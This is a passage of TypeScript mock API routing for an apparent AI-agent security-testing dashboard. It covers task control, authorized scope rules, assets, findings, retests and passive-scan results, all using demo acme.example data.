  if (segments[0] === "tasks" && segments[2] === "llm" && segments[3] === "resolution" && method === "GET") {
    const item = mockTasks.find((candidate) => candidate.id === segments[1]);
    if (!item) throw new Error("task not found");
    return {
      mainagent: mockRoleResolution(item, "mainagent"),
      planner: mockRoleResolution(item, "planner"),
      worker: mockRoleResolution(item, "worker"),
    };
  }
  if (path === "/tasks/control/batch" && method === "POST") {
    const action = body.action === "resume" ? "resume" : "pause";
    return { items: bodyIds(body.task_ids).map((id) => controlMockTask(id, action)) };
  }
  if (segments[0] === "tasks" && segments[2] === "intents" && segments[4] === "control" && method === "POST") {
    const id = segments[3];
    if (body.action === "cancel") {
      const index = mockIntents.findIndex((item) => item.id === id);
      const intent = mockIntents[index];
      if (!intent || intent.inherited || !["running", "paused", "open"].includes(intent.state)) {
        throw new Error("Worker state has changed");
      }
      const numericId = Number(id.replace(/\D/g, "")) || 0;
      const controlledIndex = mockRuntimeAgents.findIndex((agent) => String(agent.intent_id) === id);
      if (body.mode === "hard") {
        mockIntents.splice(index, 1);
        if (controlledIndex >= 0) mockRuntimeAgents.splice(controlledIndex, 1);
        return {
          id: numericId,
          state: "",
          deleted: {
            intents: 1,
            facts: 1,
            findings: 1,
            activities: mockActivity.filter((item) => item.intent_id === id).length,
          },
        };
      }
      intent.state = "deleted";
      intent.delete_reason = String(body.reason ?? "");
      if (controlledIndex >= 0) mockRuntimeAgents[controlledIndex].state = "stopped";
      return { id: numericId, state: "deleted" };
    }
    const action = body.action === "resume" ? "resume" : "pause";
    const result = controlMockIntent(id, action);
    if (!result.ok) throw new Error(result.error ?? "Worker state has changed");
    const controlled = mockRuntimeAgents.find((agent) => String(agent.intent_id) === id);
    if (controlled) {
      controlled.state = action === "pause" ? "paused" : "running";
      controlled.updated_at = new Date().toISOString();
    }
    return { id: Number(id.replace(/\D/g, "")) || 0, state: result.state };
  }
  if (segments[0] === "tasks" && segments[2] === "agents" && segments[4] === "messages") {
    const agentID = Number(segments[3]);
    if (!mockRuntimeAgents.some((agent) => agent.id === agentID)) throw new Error("agent not found");
    if (method === "GET") {
      const after = Math.max(0, Number(query.get("after") ?? 0));
      const limit = Math.min(200, Math.max(1, Number(query.get("limit") ?? 50)));
      return mockAgentMessages(agentID, after, limit);
    }
    if (method === "POST") return sendMockRuntimeMessage(agentID, body);
  }
  if (segments[0] === "tasks" && segments[2] === "agents" && segments.length === 3) {
    if (method === "GET") return runtimeRoster();
    if (method === "POST") return spawnMockRuntimeAgent(segments[1], body);
  }
  if (segments[0] === "tasks" && segments.length === 3 && segments[2] === "messages" && method === "GET") {
    const after = Math.max(0, Number(query.get("after") ?? 0));
    const limit = Math.min(200, Math.max(1, Number(query.get("limit") ?? 100)));
    return mockTaskRuntimeMessages(after, limit);
  }
  if (segments[0] === "tasks" && segments.length === 3 && segments[2] === "control" && method === "POST") {
    const action = body.action === "resume" ? "resume" : "pause";
    const result = controlMockTask(segments[1], action);
    if (!result.ok) throw new Error(result.error ?? "task state has changed");
    const item = mockTasks.find((candidate) => candidate.id === segments[1]);
    return {
      id: segments[1],
      paused: Boolean(item?.paused),
      queued: Boolean(item?.queued),
      status: item?.status ?? "",
    };
  }
  if (segments[0] === "tasks" && segments[2] === "chat" && segments[3] === "status") return { running: false };
  if (segments[0] === "tasks" && segments[2] === "chat" && segments[3] === "stop") return { status: "stopped" };
  if (path === "/active") {
    const id = String(body.id ?? mockActiveTask);
    if (mockTasks.some((item) => item.id === id)) {
      mockActiveTask = id;
      for (const item of mockTasks) item.active = item.id === id;
    }
    return { active: mockActiveTask };
  }

  if (segments[0] === "tasks" && segments[2] === "coverage" && segments.length === 3) return D.coverage;
  if (segments[0] === "tasks" && segments[2] === "coverage-graph") return D.coverageGraph;
  if (segments[0] === "tasks" && segments[2] === "asset-refs")
    return D.assetRefsFor(Number(query.get("asset_id") ?? 0));

  if (segments[0] === "tasks" && segments[2] === "authorized-scope" && segments.length === 3) {
    const scopeRows = mockTaskScopes.get(segments[1]) ?? [];
    const defaultSource = scopeRows
      .map((row) => `allow ${row.domain ?? row.net ?? row.value ?? "acme.example"}`)
      .join("\n");
    const source = method === "PUT" ? String(body.source ?? defaultSource) : defaultSource;
    return {
      source,
      digest: "sha256:8f4e2a1c9d0b7e6f5a4c3b2a19080706",
      open: !source.trim(),
      rule_count: source.trim() ? source.trim().split("\n").length : 0,
      updated_at: D.T("2026-07-26T03:45:00Z"),
    };
  }
  if (segments[0] === "tasks" && segments[2] === "scope" && segments.length === 3 && method === "GET") {
    return { scope: mockTaskScopes.get(segments[1]) ?? [] };
  }
  if (segments[0] === "tasks" && segments[2] === "scope" && segments.length === 3 && method === "POST") {
    const current = mockTaskScopes.get(segments[1]) ?? [];
    const kind = String(body.kind ?? "") as TaskScopeRow["kind"];
    const value = String(body.value ?? "").trim();
    const row: TaskScopeRow = {
      id: Date.now(),
      task_id: mockTaskAssetId(segments[1]) ?? Number(segments[1]),
      kind,
      source: "manual",
    };
    if (kind === "root_domain" || kind === "subdomain") row.domain = value;
    else if (kind === "ip" || kind === "cidr") row.net = value;
    else row.value = value;
    mockTaskScopes.set(segments[1], [...current, row]);
    return row;
  }
  if (segments[0] === "tasks" && segments[2] === "scope" && segments.length === 4 && method === "DELETE") {
    const id = Number(segments[3]);
    mockTaskScopes.set(
      segments[1],
      (mockTaskScopes.get(segments[1]) ?? []).filter((row) => row.id !== id),
    );
    return { ok: true };
  }

  if (path === "/tokens/usage")
    return {
      by_profile: [
        {
          profile_name: "Anthropic Claude",
          calls: 48,
          tasks: 3,
          input_tokens: 1926800,
          output_tokens: 147520,
          cache_read_tokens: 1291400,
          cache_write_tokens: 192000,
        },
        {
          profile_name: "OpenAI Codex",
          calls: 16,
          tasks: 1,
          input_tokens: 233000,
          output_tokens: 18700,
          cache_read_tokens: 120000,
          cache_write_tokens: 22000,
        },
      ],
      daily: D.dailyTokens.flatMap((bucket, idx) => [
        {
          profile_name: "Anthropic Claude",
          date: bucket.date,
          input_tokens: bucket.input_tokens,
          output_tokens: bucket.output_tokens,
          cache_read_tokens: bucket.cache_read_tokens,
        },
        ...(idx % 2 === 0
          ? [
              {
                profile_name: "OpenAI Codex",
                date: bucket.date,
                input_tokens: Math.round(bucket.input_tokens * 0.28),
                output_tokens: Math.round(bucket.output_tokens * 0.25),
                cache_read_tokens: Math.round(bucket.cache_read_tokens * 0.22),
              },
            ]
          : []),
      ]),
    };

  if (path === "/llm/records/by-model")
    return {
      models: [
        {
          model: "claude-opus-4-6",
          calls: 42,
          input_tokens: 1250000,
          output_tokens: 86000,
          cache_read_tokens: 940000,
          cache_write_tokens: 120000,
        },
        {
          model: "claude-haiku-4-5",
          calls: 18,
          input_tokens: 320000,
          output_tokens: 24000,
          cache_read_tokens: 180000,
          cache_write_tokens: 20000,
        },
      ],
    };

  if (path === "/workspace/list") return D.workspaceList(query.get("path") ?? "");
  if (path === "/workspace/read") return D.workspaceRead(query.get("path") ?? "");

  if (path === "/stats") return D.stats(task, { tasks: mockTasks, findings: mockFindings, activeTask: mockActiveTask });

  if (path === "/assets/counts") return mockAssetCounts(query.get("task_id"));
  if (path === "/assets" && method === "GET") {
    const type = query.get("type") ?? "";
    const taskId = query.get("task_id");
    const numericTaskId = taskId ? mockTaskAssetId(taskId) : undefined;
    const dsl = query.get("dsl") ?? "";
    const list = mockAssets.filter((asset) => {
      if (type && asset.type !== type) return false;
      if (taskId && (numericTaskId === undefined || !asset.task_ids.includes(numericTaskId))) return false;
      return !dsl || mockAssetMatchesDsl(asset, dsl);
    });
    const limit = Number(query.get("limit") ?? 50);
    const offset = Number(query.get("offset") ?? 0);
    const page = list.slice(offset, offset + limit).map((asset) => (taskId ? mockAssetForTask(taskId, asset) : asset));
    return { count: page.length, total: list.length, assets: page };
  }
  if (path === "/assets" && method === "DELETE") {
    const ids = new Set(Array.isArray(body.ids) ? body.ids.map(Number) : []);
    let deleted = 0;
    for (let index = mockAssets.length - 1; index >= 0; index--) {
      if (!ids.has(mockAssets[index].id)) continue;
      mockAssets.splice(index, 1);
      deleted++;
    }
    return { deleted };
  }
  if (segments[0] === "tasks" && segments[2] === "assets" && segments.length === 3 && method === "POST") {
    const item = mockTasks.find((candidate) => candidate.id === segments[1]);
    const numericTaskId = mockTaskAssetId(segments[1]);
    if (!item || numericTaskId === undefined) throw new Error("task not found");
    if (Array.isArray(body.scope)) {
      if (body.scope.length === 0) throw new Error("fill in a valid test scope");
      const rules: CompanyScopeRule[] = body.scope.map((candidate, index) => {
        if (typeof candidate === "string") {
          const issue = classifyCompanyScopeLine(candidate, index + 1);
          if (!issue.rule || issue.error)
            throw new Error(`Scope entry ${index + 1} is invalid: ${issue.error ?? "unrecognized"}`);
          return issue.rule;
        }
        const scopeCandidate = candidate as { kind?: unknown; value?: unknown };
        const value = String(scopeCandidate?.value ?? "").trim();
        const rule =
          scopeCandidate?.kind && isCompanyScopeKind(scopeCandidate.kind)
            ? { kind: scopeCandidate.kind, value }
            : classifyCompanyScopeLine(value, index + 1).rule;
        const error = rule ? companyScopeRuleError(rule) : "unrecognized";
        if (!rule || error) throw new Error(`Scope entry ${index + 1} is invalid: ${error}`);
        return rule;
      });
      const mutation: TaskAssetScopeMutation = {
        requested: rules.length,
        assets_linked: 0,
        assets_existing: 0,
        scopes_added: 0,
        scopes_existing: 0,
      };
      const currentScopes = mockTaskScopes.get(segments[1]) ?? [];
      const scopeKeys = new Set(
        currentScopes.map((row) => `${row.kind}|${row.domain ?? row.net ?? row.value ?? row.company_id ?? ""}`),
      );
      for (const rule of rules) {
        const normalized = normalizeCompanyScopeValue(rule);
        const scope: TaskScopeRow = {
          id: Date.now() + currentScopes.length,
          task_id: numericTaskId,
          kind: rule.kind === "domain" ? "root_domain" : rule.kind,
          source: "manual",
          reason: "manually added by the user on the test assets page",
        };
        if (rule.kind === "domain") scope.domain = normalized;
        else if (rule.kind === "ip") scope.net = `${normalized}/${normalized.includes(":") ? 128 : 32}`;
        else if (rule.kind === "cidr") scope.net = normalized;
        else scope.value = normalized;
        const scopeKey = `${scope.kind}|${scope.domain ?? scope.net ?? scope.value ?? ""}`;
        if (scopeKeys.has(scopeKey)) mutation.scopes_existing++;
        else {
          scopeKeys.add(scopeKey);
          currentScopes.push(scope);
          mutation.scopes_added++;
        }

        if (rule.kind !== "domain" && rule.kind !== "ip") continue;
        const type = rule.kind === "domain" ? "root_domain" : "ip";
        let asset = mockAssets.find((candidate) =>
          type === "root_domain"
            ? candidate.type === type && candidate.domain === normalized
            : candidate.type === type && candidate.ip === normalized,
        );
        const alreadyLinked = asset?.task_ids.includes(numericTaskId) ?? false;
        if (!asset) {
          asset = {
            id: mockAssets.reduce((max, candidate) => Math.max(max, candidate.id), 0) + 1,
            type,
            task_ids: [],
            ...(type === "root_domain" ? { domain: normalized, root_domain: normalized } : { ip: normalized }),
            last_seen: new Date().toISOString(),
          };
          mockAssets.push(asset);
        }
        if (alreadyLinked) mutation.assets_existing++;
        else {
          asset.task_ids.push(numericTaskId);
          mutation.assets_linked++;
        }
        setMockTaskAssetSource(segments[1], asset.id, {
          task_source: "manual",
          task_source_summary: "manually added by the user on the test assets page",
          task_source_node_id: undefined,
        });
      }
      mockTaskScopes.set(segments[1], currentScopes);
      return mutation;
    }
    const ids = [...new Set(Array.isArray(body.asset_ids) ? body.asset_ids.map(Number) : [])];
    const sourceSummary = String(body.source_summary ?? "").trim();
    if (ids.length === 0 || ids.length > 100 || !sourceSummary)
      throw new Error("select assets and fill in the source note");
    const requestedAssets = ids.map((id) => mockAssets.find((asset) => asset.id === id));
    if (requestedAssets.some((asset) => !asset)) throw new Error("asset not found");
    const mutation: TaskAssetMutation = { requested: ids.length, attached: 0, existing: 0 };
    for (const asset of requestedAssets) {
      if (!asset) continue;
      if (asset.task_ids.includes(numericTaskId)) mutation.existing++;
      else {
        asset.task_ids.push(numericTaskId);
        mutation.attached++;
      }
      setMockTaskAssetSource(segments[1], asset.id, {
        task_source: "manual",
        task_source_summary: sourceSummary,
        task_source_node_id: undefined,
      });
    }
    return mutation;
  }
  if (segments[0] === "tasks" && segments[2] === "assets" && segments.length === 4 && method === "DELETE") {
    const numericTaskId = mockTaskAssetId(segments[1]);
    const asset = mockAssets.find((item) => item.id === Number(segments[3]));
    if (numericTaskId === undefined || !asset) throw new Error("task or asset not found");
    if (!asset.task_ids.includes(numericTaskId)) throw new Error("asset is not linked to the current task");
    asset.task_ids = asset.task_ids.filter((id) => id !== numericTaskId);
    deleteMockTaskAssetSources(segments[1], asset.id);
    return { detached: asset.id };
  }
  if (segments[0] === "tasks" && segments[2] === "intent-assets" && segments.length === 3 && method === "GET") {
    let mappings: Array<{ intentId: string; assetId: number; summary: string }> = [];
    if (segments[1] === "t-acme-web") {
      mappings = [
        {
          intentId: "i3",
          assetId: 6,
          summary: "The admin feature enumeration intent was selected from the preceding subdomain finding",
        },
        { intentId: "i5", assetId: 3, summary: "The order API testing intent was selected from the API task goal" },
      ];
    } else if (segments[1] === "t-acme-api") {
      mappings = [
        { intentId: "i5", assetId: 3, summary: "The order API testing intent was selected from the API task goal" },
      ];
    }
    const sourceTaskId = mockTaskAssetId(segments[1]) ?? 0;
    const assets: IntentAsset[] = mappings.flatMap((mapping) => {
      const storedAsset = mockAssets.find((item) => item.id === mapping.assetId);
      if (!storedAsset) return [];
      const asset = mockAssetForTask(segments[1], storedAsset);
      return [
        {
          intent_id: mapping.intentId,
          asset_id: asset.id,
          type: asset.type,
          label: asset.domain ?? asset.ip ?? asset.app_name ?? asset.url ?? asset.service_name ?? `#${asset.id}`,
          source: asset.task_source ?? "agent",
          source_summary: asset.task_source_summary ?? mapping.summary,
          source_node_id: asset.task_source_node_id,
          source_task_id: sourceTaskId,
          inherited: false,
        },
      ];
    });
    return { assets };
  }

  if (path === "/companies" && method === "GET") return structuredClone(mockCompanies);
  if (path === "/companies" && method === "POST") {
    const name = String(body.name ?? "").trim();
    if (!name) throw new Error("company name cannot be empty");
    if (mockCompanies.some((company) => company.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("company already exists");
    }
    const id = mockCompanies.reduce((max, company) => Math.max(max, company.id), 0) + 1;
    const scopeResult = mockScopeRows(id, body.scope);
    const company: Company = { id, name, asset_count: 0, scope: scopeResult.rows };
    mockCompanies.push(company);
    return {
      id,
      created: true,
      scope_added: scopeResult.rows.length,
      scope_skipped: scopeResult.skipped,
      scope_invalid: scopeResult.invalid,
    };
  }
  if (segments[0] === "companies" && segments[2] === "scope" && method === "POST") {
    const company = mockCompanies.find((item) => item.id === Number(segments[1]));
    if (!company) throw new Error("company not found");
    const reset = body.reset === true;
    const scopeResult = mockScopeRows(company.id, body.scope, reset ? [] : (company.scope ?? []));
    if (reset && scopeResult.invalid > 0) {
      throw new Error("company scope contains invalid rules; the original scope was not overwritten");
    }
    company.scope = reset ? scopeResult.rows : [...(company.scope ?? []), ...scopeResult.rows];
    return { added: scopeResult.rows.length, skipped: scopeResult.skipped, invalid: scopeResult.invalid };
  }
  if (segments[0] === "companies" && segments.length === 2 && method === "DELETE") {
    const id = Number(segments[1]);
    const index = mockCompanies.findIndex((item) => item.id === id);
    if (index < 0) throw new Error("company not found");
    mockCompanies.splice(index, 1);
    let assetsDeleted = 0;
    for (let assetIndex = mockAssets.length - 1; assetIndex >= 0; assetIndex--) {
      const asset = mockAssets[assetIndex];
      if (asset.company_id !== id) continue;
      if (body.delete_assets === true) {
        mockAssets.splice(assetIndex, 1);
        assetsDeleted++;
      } else {
        delete asset.company_id;
      }
    }
    return { deleted: 1, assets_deleted: assetsDeleted };
  }

  if (path === "/exploration/frontier") return D.frontier;
  if (path === "/exploration/findings/stats") {
    const vulnclasses = Array.from(new Set(mockFindings.map((finding) => finding.vulnclass))).sort();
    const taskMap = new Map<string, { name: string; description: string; count: number }>();
    for (const finding of mockFindings) {
      if (!finding.task_id) continue;
      const owner = mockTasks.find((candidate) => candidate.id === finding.task_id);
      const current = taskMap.get(finding.task_id) ?? {
        name: owner?.name ?? "",
        description: finding.task_description ?? "",
        count: 0,
      };
      current.count++;
      taskMap.set(finding.task_id, current);
    }
    const tasks = Array.from(taskMap, ([id, value]) => ({
      id,
      name: value.name,
      description: value.description,
      count: value.count,
    }));
    return {
      total: mockFindings.length,
      pending: mockFindings.filter((finding) => finding.status === "pending").length,
      critical: mockFindings.filter((finding) => finding.severity === "critical").length,
      high: mockFindings.filter((finding) => finding.severity === "high").length,
      medium: mockFindings.filter((finding) => finding.severity === "medium").length,
      low: mockFindings.filter((finding) => finding.severity === "low").length,
      vulnclasses,
      tasks,
    };
  }
  if (path === "/exploration/findings/asset-tree") {
    const list = mockApplyAssetScope(mockFilterFindings(query), null);
    return { nodes: mockBuildAssetTree(list), finding_total: list.length, truncated: false };
  }
  if (path === "/exploration/findings/groups") {
    const severityOrder = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(query), query.get("asset_scope"));
    const grouped = new Map<string, typeof list>();
    for (const finding of list) {
      const key = finding.task_id ?? "__unassigned__";
      grouped.set(key, [...(grouped.get(key) ?? []), finding]);
    }
    const groups = Array.from(grouped, ([key, items]) => {
      const owner = mockTasks.find((candidate) => candidate.id === key);
      return {
        task_id: key === "__unassigned__" ? null : key,
        task_name: owner?.name ?? "",
        task_description: owner?.description ?? items[0]?.task_description ?? "",
        task_status: owner?.status ?? "",
        count: items.length,
        critical: items.filter((finding) => finding.severity === "critical").length,
        high: items.filter((finding) => finding.severity === "high").length,
        medium: items.filter((finding) => finding.severity === "medium").length,
        low: items.filter((finding) => finding.severity === "low").length,
        last_found_at: items.reduce((latest, finding) => (finding.ts > latest ? finding.ts : latest), ""),
        max_severity: Math.max(...items.map((finding) => severityOrder[finding.severity])),
      };
    });
    groups.sort((left, right) =>
      query.get("sort") === "severity"
        ? right.max_severity - left.max_severity || right.last_found_at.localeCompare(left.last_found_at)
        : right.last_found_at.localeCompare(left.last_found_at),
    );
    const rawPage = Number(query.get("page") ?? 1);
    const rawPageSize = Number(query.get("limit") ?? 10);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(100, Math.floor(rawPageSize)) : 10;
    return {
      items: groups.slice((page - 1) * pageSize, page * pageSize),
      total: groups.length,
      finding_total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/findings/retests/active" && method === "GET") {
    return {
      retests: mockRetests
        .filter((item) => ["pending", "running"].includes(item.status) && item.conversation_id != null)
        .map((item) => ({
          id: item.id,
          finding_id: D.findings[item.finding_id - 1].id,
          conversation_id: item.conversation_id,
          status: item.status,
        })),
    };
  }
  if (segments[0] === "exploration" && segments[1] === "findings" && segments[3] === "retests") {
    const finding = mockFindings.find((item) => item.id === segments[2]);
    if (!finding) throw new Error("finding not found");
    const findingId = D.findings.findIndex((item) => item.id === finding.id) + 1;
    if (method === "GET")
      return { retests: structuredClone(mockRetests.filter((item) => item.finding_id === findingId)) };
    if (method === "POST") {
      const existing = mockRetests.find(
        (item) => item.finding_id === findingId && ["pending", "running"].includes(item.status),
      );
      if (existing) return { retest: structuredClone(existing), created: false };
      const now = new Date().toISOString();
      const conversationId = mockConversations.reduce((max, item) => Math.max(max, item.id), 0) + 1;
      mockConversations.unshift({
        id: conversationId,
        agent_key: "retester",
        title: `Retest #${finding.id} · ${finding.name || finding.vulnclass}`,
        pinned: false,
        created_at: now,
        updated_at: now,
      });
      const retest: FindingRetest = {
        id: mockRetests.length + 1,
        finding_id: findingId,
        conversation_id: conversationId,
        status: "running",
        verdict: "",
        notes: String(body.notes ?? ""),
        summary: "",
        evidence: "",
        error: "",
        created_at: now,
        started_at: now,
        finished_at: null,
      };
      mockRetests.unshift(retest);
      mockRetestMessages[conversationId] = [
        {
          seq: 1,
          worker: "retester",
          ts: now,
          kind: "user",
          summary: `Please retest finding #${finding.id}`,
          detail: retest.notes,
        },
        {
          seq: 2,
          worker: "retester",
          ts: now,
          kind: "text",
          summary: "Demo retest in progress (no requests sent to the target)",
          detail: "Demo retest in progress (no requests sent to the target)",
        },
      ];
      return { retest: structuredClone(retest), created: true };
    }
  }
  if (segments[0] === "exploration" && segments[1] === "findings" && segments[3] === "deepen" && method === "POST") {
    const finding = mockFindings.find((candidate) => candidate.id === segments[2]);
    const description = String(body.description ?? "").trim();
    if (!description) throw new Error("description is required");
    if ([...description].length > 4000) throw new Error("description must be at most 4000 characters");
    if (!finding) throw new Error("finding not found");
    if (!finding.task_id || !mockTasks.some((candidate) => candidate.id === finding.task_id)) {
      throw new Error("finding origin task or node is no longer available");
    }
    return { task_id: finding.task_id, intent_id: `mock-deepen-${Date.now()}`, state: "open", queued: false };
  }
  if (segments[0] === "exploration" && segments[1] === "findings" && segments[3] === "traffic") {
    const findingId = segments[2];
    if (!mockFindings.some((item) => item.id === findingId)) throw new Error("finding not found");
    const bindings = mockTrafficBindings(findingId);
    const bumpVersion = () => {
      mockFindingTrafficVersion[findingId] = (mockFindingTrafficVersion[findingId] ?? 1) + 1;
    };

    if (segments.length === 5 && segments[4] !== "order" && method === "GET") {
      const binding = bindings.find((item) => item.id === segments[4]);
      if (!binding) throw new Error("evidence not found");
      const messageBody = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      return {
        binding: structuredClone(binding),
        request: mockEvidencePreview(messageBody.req),
        response: mockEvidencePreview(messageBody.resp),
      };
    }
    if (segments.length === 6 && segments[5] === "body" && method === "GET") {
      const binding = bindings.find((item) => item.id === segments[4]);
      if (!binding) throw new Error("evidence not found");
      const messageBody = mockEvidenceBodies[binding.snapshot.source_traffic_id] ?? { req: "", resp: "" };
      return mockEvidencePreview(query.get("side") === "request" ? messageBody.req : messageBody.resp);
    }
    if (segments.length === 4 && method === "POST") {
      const refs = Array.isArray(body.traffic_refs) ? (body.traffic_refs as MockBindingSeed[]) : [];
      for (const ref of refs) {
        if (!ref.traffic_id || bindings.some((item) => item.snapshot.source_traffic_id === ref.traffic_id)) continue;
        bindings.push({
          id: String(++mockBindingSeq),
          finding_id: findingId,
          snapshot_id: `snap-${ref.traffic_id}`,
          role: ref.role ?? "supporting",
          note: ref.note ?? "",
          position: bindings.length,
          created_at: new Date().toISOString(),
          snapshot: mockBuildSnapshot(ref.traffic_id),
        });
      }
      bumpVersion();
      return mockTrafficSummary(findingId);
    }
    if (segments.length === 5 && segments[4] === "order" && method === "PUT") {
      const order = Array.isArray(body.binding_ids) ? (body.binding_ids as string[]) : [];
      bindings.sort((left, right) => order.indexOf(left.id) - order.indexOf(right.id));
      bumpVersion();
      return mockTrafficSummary(findingId);
    }
    if (segments.length === 5 && (method === "PATCH" || method === "DELETE")) {
      const index = bindings.findIndex((item) => item.id === segments[4]);
      if (index < 0) throw new Error("evidence not found");
      if (method === "DELETE") {
        bindings.splice(index, 1);
      } else {
        if (typeof body.role === "string") bindings[index].role = body.role as TrafficEvidenceRole;
        if (typeof body.note === "string") bindings[index].note = body.note;
      }
      bumpVersion();
      return mockTrafficSummary(findingId);
    }
    return mockTrafficSummary(findingId);
  }
  if (segments[0] === "exploration" && segments[1] === "findings" && segments.length === 3 && segments[2] !== "stats") {
    const finding = mockFindings.find((item) => item.id === segments[2]);
    if (!finding) return {};
    if (method === "PATCH") {
      if (typeof body.status === "string") finding.status = body.status as typeof finding.status;
      if (typeof body.severity === "string") finding.severity = body.severity as typeof finding.severity;
      if (typeof body.name === "string") finding.name = body.name;
      if (typeof body.vulnclass === "string") finding.vulnclass = body.vulnclass;
    }
    const contextTaskId = query.get("context_task");
    const contextTask = contextTaskId ? mockTasks.find((item) => item.id === contextTaskId) : undefined;
    const inherited = Boolean(
      contextTask &&
        finding.task_id &&
        finding.task_id !== contextTask.id &&
        contextTask.source_task_ids?.includes(finding.task_id),
    );
    return {
      ...finding,
      finding_id: finding.id,
      traffic_count: mockTrafficCount(finding.id),
      ...(inherited ? { inherited: true, source_task_id: finding.task_id } : {}),
    };
  }
  if (path === "/exploration/findings") {
    const withId = (finding: (typeof mockFindings)[number]) => ({
      ...finding,
      report: undefined,
      finding_id: finding.id,
      traffic_count: mockTrafficCount(finding.id),
    });
    if (task) {
      const owner = mockTasks.find((item) => item.id === task);
      const sources = new Set(owner?.source_task_ids ?? []);
      return mockFindings
        .filter((finding) => finding.task_id === task || (finding.task_id != null && sources.has(finding.task_id)))
        .map((finding) => ({
          ...withId(finding),
          ...(finding.task_id !== task ? { inherited: true, source_task_id: finding.task_id } : {}),
        }));
    }
    if (!query.has("page") && !query.has("limit")) return mockFindings.map(withId);
    const severities = { critical: 4, high: 3, medium: 2, low: 1 } as const;
    const list = mockApplyAssetScope(mockFilterFindings(query), query.get("asset_scope"));
    list.sort((a, b) =>
      query.get("sort") === "severity"
        ? severities[b.severity] - severities[a.severity] || +new Date(b.ts) - +new Date(a.ts)
        : +new Date(b.ts) - +new Date(a.ts),
    );
    const rawPage = Number(query.get("page") ?? 1);
    const rawPageSize = Number(query.get("limit") ?? 20);
    const page = Number.isFinite(rawPage) && rawPage > 0 ? Math.floor(rawPage) : 1;
    const pageSize = Number.isFinite(rawPageSize) && rawPageSize > 0 ? Math.min(200, Math.floor(rawPageSize)) : 20;
    return {
      items: list.slice((page - 1) * pageSize, page * pageSize).map(withId),
      total: list.length,
      page,
      page_size: pageSize,
    };
  }
  if (path === "/exploration/intents") {
    if (query.has("page")) {
      const before = Number(query.get("before") ?? 0);
      const limit = Math.max(1, Number(query.get("limit") ?? 300));
      let list = mockIntents;
      if (before > 0) list = list.filter((intent) => Number(intent.id.replace(/\D/g, "") || intent.id) < before);
      return { items: list.slice(0, limit), has_more: list.length > limit };
    }
    return mockIntents;
  }
  if (path === "/exploration/tokens") {
    const selectedTask = task ? mockTasks.find((item) => item.id === task) : undefined;
    return { workers: D.tokenWorkers, sessions: D.tokenSessions, total: selectedTask?.tokens ?? D.tokenTotal };
  }
  if (path === "/exploration/graph") return D.explorationGraph;
  if (path === "/exploration/nodes") {
    const all = D.explorationGraph.nodes;
    const kinds = new Set((query.get("kind") ?? "").split(",").filter(Boolean));
    const states = new Set((query.get("state") ?? "").split(",").filter(Boolean));
    const needle = (query.get("q") ?? "").trim().toLowerCase();
    const ascending = query.get("order") === "asc";
    const page = Math.max(1, Number(query.get("page") ?? 1));
    const size = Math.min(200, Math.max(1, Number(query.get("size") ?? 20)));
    const rank = (id: string) => all.findIndex((node) => node.id === id);
    const matched = all
      .filter((node) => (kinds.size === 0 || kinds.has(node.type)) && (states.size === 0 || states.has(node.state)))
      .filter(
        (node) =>
          !needle || `${node.payload ?? ""} ${node.origin} ${node.id}`.toLowerCase().includes(needle.replace(/^#/, "")),
      )
      .sort((a, b) => {
        const difference = Date.parse(a.ts) - Date.parse(b.ts) || rank(a.id) - rank(b.id);
        return ascending ? difference : -difference;
      });
    const items = matched.slice((page - 1) * size, page * size);
    const onPage = new Set(items.map((node) => node.id));
    const edges = D.explorationGraph.edges.filter((edge) => onPage.has(edge.src) || onPage.has(edge.dst));
    const refs: Record<string, (typeof all)[number]> = {};
    for (const edge of edges) {
      for (const id of [edge.src, edge.dst]) {
        if (onPage.has(id) || refs[id]) continue;
        const node = all.find((candidate) => candidate.id === id);
        if (node) refs[id] = node;
      }
    }
    const assets: Record<string, FindingAsset[]> = {};
    for (const id of new Set([...onPage, ...Object.keys(refs)])) {
      const anchored = D.nodeAssetsFor(id);
      if (anchored.length > 0) assets[id] = anchored;
    }
    return { items, total: matched.length, page, size, edges, refs, assets };
  }
  if (path === "/exploration/activity" && segments.length === 2) {
    const since = Number(query.get("since") ?? 0);
    const limit = Math.max(1, Number(query.get("limit") ?? 300));
    const items = mockActivity.filter((item) => item.seq > since).slice(0, limit);
    return { items, cursor: items.length ? items[items.length - 1].seq : since };
  }
  if (segments[0] === "exploration" && segments[1] === "activity" && segments.length === 3) {
    const item = mockActivity.find((candidate) => candidate.seq === Number(segments[2]));
    return { detail: item?.detail ?? item?.summary ?? "" };
  }
  if (path === "/tokens/daily") return D.dailyTokens;
  if (path === "/tokens/conversations") return D.convTokens;

  if (path === "/audit") return D.audit;
  if (path === "/traffic" && method === "DELETE") return { deleted: 0 };
  if (path === "/traffic/hosts" && method === "DELETE") return { deleted: (body.hosts as unknown[])?.length ?? 0 };
  if (path === "/traffic/hosts") return { hosts: D.trafficHosts };
  if (path === "/traffic/passive" && method === "GET") {
    return {
      enabled: true,
      count: 4,
      findings: [
        {
          rule_id: "exposed-git-head",
          severity: "high",
          title: "Exposed .git/HEAD repository metadata",
          host: "www.acme.example",
          path_template: "/.git/HEAD",
          exchange_id: "x-3",
          sample_url: "https://www.acme.example/.git/HEAD",
          evidence: "HTTP 200 text/plain returning ref: refs/heads/main",
          count: 1,
        },
        {
          rule_id: "missing-csp-header",
          severity: "medium",
          title: "Missing Content-Security-Policy header on authenticated admin console",
          host: "admin.acme.example",
          path_template: "/dashboard",
          exchange_id: "x-6",
          sample_url: "https://admin.acme.example/dashboard",
          evidence: "HTML document served without Content-Security-Policy or X-Frame-Options",
          count: 3,
        },
        {
          rule_id: "weak-session-cookie",
          severity: "medium",
          title: "Session cookie missing SameSite and HttpOnly attributes",
          host: "admin.acme.example",
          path_template: "/login",
          exchange_id: "x-5",
          sample_url: "https://admin.acme.example/login",
          evidence: "Set-Cookie: sid=... lacks HttpOnly and SameSite=Lax/Strict",
          count: 1,
        },
        {
          rule_id: "server-error-disclosure",
          severity: "low",
          title: "Internal server error response exposes stack trace details",
          host: "shop.acme.example",
          path_template: "/api/import",
          exchange_id: "x-15",
          sample_url: "https://shop.acme.example/api/import",
          evidence: "HTTP 500 JSON payload includes Fastjson class loader exception frame",
